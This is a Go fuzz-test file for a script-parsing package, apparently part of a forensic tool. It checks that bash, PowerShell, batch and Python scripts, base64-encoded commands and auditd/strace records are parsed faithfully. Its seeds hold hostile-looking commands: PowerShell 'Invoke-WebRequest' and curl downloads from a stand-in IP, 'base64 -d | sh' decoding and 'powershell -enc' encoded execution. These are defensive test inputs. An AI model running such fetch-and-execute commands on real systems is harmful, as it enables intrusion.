package parse

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
	"unicode"
	"unicode/utf16"
	"unicode/utf8"
)

// readers are the parsers of a text, in the order the fuzz tests number them.
func readers() []func(string) Script {
	return []func(string) Script{ExtractBash, ExtractPowerShell, ExtractBatch, ExtractPython, ExtractCommand}
}

// scripts gives the fixtures of a folder with the number of the parser that reads each.
func scripts(tb testing.TB) map[string]int {
	tb.Helper()
	number := map[string]int{".sh": 0, ".ps1": 1, ".bat": 2, ".cmd": 2, ".py": 3}
	found := map[string]int{}
	names, err := filepath.Glob("../evidencetest/testdata/*/*")
	if err != nil || len(names) == 0 {
		tb.Fatalf("%d fixtures: %v", len(names), err)
	}
	for _, name := range names {
		n, is := number[filepath.Ext(name)]
		data, err := os.ReadFile(name)
		if err != nil {
			tb.Fatal(err)
		}
		if is && utf8.Valid(data) {
			found[string(data)] = n
		}
	}
	return found
}

// held is how many bytes the strings of a script hold.
func held(s Script) int {
	n := 0
	for _, c := range s.Commands {
		n += len(c.Tool) + len(c.Text)
	}
	for _, v := range s.Variables {
		n += len(v.Name) + len(v.Value)
	}
	for _, x := range s.Transforms {
		n += len(x.Method) + len(x.Text)
	}
	for _, list := range [][]string{s.Writes, s.Reads, s.Imports} {
		for _, text := range list {
			n += len(text)
		}
	}
	return n
}

// FuzzExtract: whatever the script, it is read alike twice, each thing read
// from it names a line it has, a command quotes that line, and all of it
// together is no more than a script of its size can hold.
func FuzzExtract(f *testing.F) {
	for text, n := range scripts(f) {
		f.Add(n, text)
	}
	for _, seed := range []string{
		"echo $(a $(b `c`)) > >(tee x) &> y", ">>>>>>>>", "find -exec find -exec find -exec id", "a \\\nb \\", "cat <<'E O'\nx\nE O\nid",
		"x = \"ab\"\ny = f\"{x}{x}{x}\"\nz = f'''{y}'''", "import a.b as c, d\nc.e.f((((1", "for /f %i in ('id') do (a ^& b", "if exist x if exist y cmd /c \"cmd /c id\"",
		"<# a #> id\n$x = @\"\nid\n\"@\n& 'a b' -c", "sh -c \"sh -c 'python -c \\\"import os; os.system(1)\\\"'\"",
	} {
		for n := range readers() {
			f.Add(n, seed)
		}
	}
	f.Fuzz(func(t *testing.T, n int, text string) {
		if n < 0 || n >= len(readers()) || len(text) > 4<<10 || !utf8.ValidString(text) {
			t.Skip()
		}
		s := readers()[n](text)
		if again := readers()[n](text); !reflect.DeepEqual(s, again) {
			t.Fatalf("read twice: %+v and %+v", s, again)
		}
		if most := 256 * (len(text) + 64); held(s) > most {
			t.Errorf("%d bytes were read from %d", held(s), len(text))
		}
		lines := strings.Split(text, "\n")
		at := func(what string, line int) {
			if line < 1 || line > len(lines) {
				t.Errorf("%s stands on line %d of %d", what, line, len(lines))
			}
		}
		for _, v := range s.Variables {
			at("the variable "+v.Name, v.Line)
		}
		for _, x := range s.Transforms {
			at(x.Method, x.Line)
		}
		// Python gives a command the words of a list or a variable, which stand elsewhere.
		python := n == 3 || strings.Contains(strings.ToLower(text), "python")
		for _, c := range s.Commands {
			at(c.Tool, c.Line)
			if c.Tool == "" || len(c.Text) > maxText || !utf8.ValidString(c.Text) {
				t.Errorf("the command %+v has no name, or a text that is too long or cut inside a character", c)
			}
			rest := bare(strings.Join(lines[min(c.Line, len(lines))-1:], "\n"))
			// A comment inside a command of PowerShell is no part of it, so its text may have gaps.
			if (n == 1 || n == 4) && strings.Contains(text, "<#") {
				rest = follows(rest, bare(c.Text))
			}
			if !python && !strings.Contains(rest, bare(c.Text)) {
				t.Errorf("line %d does not hold %q", c.Line, c.Text)
			}
		}
	})
}

// follows returns part where its bytes stand in a text one after another, with
// or without others between them, and nothing where they do not.
func follows(text, part string) string {
	n := 0
	for i := 0; i < len(text) && n < len(part); i++ {
		if text[i] == part[n] {
			n++
		}
	}
	return part[:n]
}

// bare is a text without its space and what quotes or escapes another character.
func bare(text string) string {
	return strings.Map(func(r rune) rune {
		if unicode.IsSpace(r) || strings.ContainsRune("\\'\"`^$_;,", r) {
			return -1
		}
		return r
	}, text)
}

// FuzzLaterCommand: no line of a script hides a command on a later line, but
// for what holds the lines after it: a here-document, an array, a here-string,
// a comment of several lines and an open bracket or quote of Python.
func FuzzLaterCommand(f *testing.F) {
	for text, n := range scripts(f) {
		f.Add(n, text)
	}
	for _, seed := range []string{
		`echo "cat <EOF"`, "echo a \\", "a='b", "$m = \"admin@\"", "rem ^", "x ^", "# (", "if x (", "echo <", "case x in", "{", "a#b", "$x = '@'", "'@", "@", "x = 1 # it's",
	} {
		for n := range 4 {
			f.Add(n, seed)
		}
	}
	f.Fuzz(func(t *testing.T, n int, before string) {
		const tool = "zqprobe"
		holds := []string{"<< =(", "<# @\" @' \u201c \u201d \u2018 \u2019", "", "( [ { ' \" \\"}
		if n < 0 || n >= len(holds) || len(before) > 4<<10 || strings.Contains(strings.ToLower(before), tool) {
			t.Skip()
		}
		for _, mark := range strings.Fields(holds[n]) {
			if strings.Contains(before, mark) {
				t.Skip()
			}
		}
		line := tool + " 198.51.100.7"
		if n == 3 {
			line = "os.system('" + line + "')"
		}
		text := before + "\n\n" + line
		at := strings.Count(text, "\n") + 1
		if !slices.ContainsFunc(readers()[n](text).Commands, func(c Command) bool { return c.Tool == tool && c.Line == at }) {
			t.Errorf("%q hides the command on line %d", before, at)
		}
	})
}

// wide is a text as PowerShell encodes it: UTF-16, little-endian.
func wide(text string) []byte {
	var out []byte
	for _, unit := range utf16.Encode([]rune(text)) {
		out = binary.LittleEndian.AppendUint16(out, unit)
	}
	return out
}

// FuzzDecoded: a command that is carried encoded, in any of the forms, is
// read as it was written, whatever stands before it.
func FuzzDecoded(f *testing.F) {
	const command = "Invoke-WebRequest http://198.51.100.7/a.ps1 -OutFile a.ps1"
	for form := range 7 {
		f.Add(form, "# a\n", command)
	}
	f.Add(0, "", "whoami # \u0440\u0430\u0437\u0432\u0435\u0434\u043a\u0430 \u0443\u0437\u043b\u0430")
	f.Add(3, "echo QUJD | base64 -d\n", "id;\tid\r\nid")
	f.Fuzz(func(t *testing.T, form int, before, command string) {
		printable := func(r rune) bool { return unicode.IsPrint(r) || r == '\n' || r == '\r' || r == '\t' }
		plain := strings.IndexFunc(command, func(r rune) bool { return !printable(r) || r == utf8.RuneError }) < 0
		ascii := 0
		for i := range len(command) {
			if command[i] < utf8.RuneSelf {
				ascii++
			}
		}
		// The forms take a literal of 24 characters or more, which 18 bytes give, and a script holds some ASCII.
		if !plain || len(command) < 18 || ascii < 4 || len(command) > 1<<10 || len(before) > 1<<10 {
			t.Skip()
		}
		inUTF16, inUTF8 := base64.StdEncoding.EncodeToString(wide(command)), base64.StdEncoding.EncodeToString([]byte(command))
		forms := []string{
			"powershell -enc " + inUTF16, "powershell.exe -NoP -EncodedCommand \"" + inUTF16 + "\"", "[Convert]::FromBase64String('" + inUTF16 + "')", "echo " + inUTF8 + " | base64 -d | sh",
			"base64 -d <<< " + inUTF8, "b64decode(b\"" + inUTF8 + "\")", "atob(`" + inUTF8 + "`)",
		}
		if form < 0 || form >= len(forms) {
			t.Skip()
		}
		found := Decoded(before + "\n" + forms[form])
		if len(found) > maxPayloads {
			t.Errorf("%d payloads", len(found))
		}
		if len(found) < maxPayloads && !slices.ContainsFunc(found, func(p Payload) bool { return p.Text == command }) {
			t.Errorf("%q does not give back %q: %q", forms[form], command, found)
		}
	})
}

// FuzzRecorded: the arguments of a program that auditd or strace recorded
// are read as they were given, in the order they were given.
func FuzzRecorded(f *testing.F) {
	for _, seed := range []string{"curl\x00-s\x00http://198.51.100.7/a b", "sh\x00-c\x00id; echo \"a\" 'b'", "a\x00\x00b", "a\x00=b a1=c\x00DEAD", "touch\x00\u00e9", "x\x00\\n\\"} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, joined string) {
		args := strings.Split(joined, "\x00")
		if !utf8.ValidString(joined) || strings.ContainsFunc(joined, func(r rune) bool { return r != 0 && unicode.IsControl(r) }) || len(args) > 20 || args[0] == "" || strings.Contains(joined, "(null)") {
			t.Skip()
		}
		want := strings.TrimSpace(commandLine(args))
		if want == "" {
			t.Skip()
		}
		record := "type=EXECVE msg=audit(1766743200.123:45): argc=" + fmt.Sprint(len(args))
		call := make([]string, len(args))
		for i, arg := range args {
			// The kernel writes an argument with a space, a quote or a byte outside ASCII in hexadecimal.
			if strings.ContainsFunc(arg, func(r rune) bool { return r <= ' ' || r == '"' || r >= 0x7f }) {
				record += fmt.Sprintf(" a%d=%s", i, strings.ToUpper(hex.EncodeToString([]byte(arg))))
			} else {
				record += fmt.Sprintf(" a%d=%q", i, "") + arg + `"`
				record = strings.Replace(record, `""`+arg+`"`, `"`+arg+`"`, 1)
			}
			call[i] = `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(arg) + `"`
		}
		if found := Audited("type=SYSCALL msg=audit(1766743200.123:45): syscall=59\n" + record + "\n"); !slices.Equal(found, []string{want}) {
			t.Errorf("auditd recorded %q and %q was read from %q", want, found, record)
		}
		traced := `execve("/bin/x", [` + strings.Join(call, ", ") + `], 0x7ffc00 /* 20 vars */) = 0`
		if ascii := !strings.ContainsFunc(joined, func(r rune) bool { return r >= 0x7f }); !ascii {
			return
		}
		if found := Traced("42 " + traced + "\n"); !slices.Equal(found, []string{want}) {
			t.Errorf("strace recorded %q and %q was read from %q", want, found, traced)
		}
	})
}
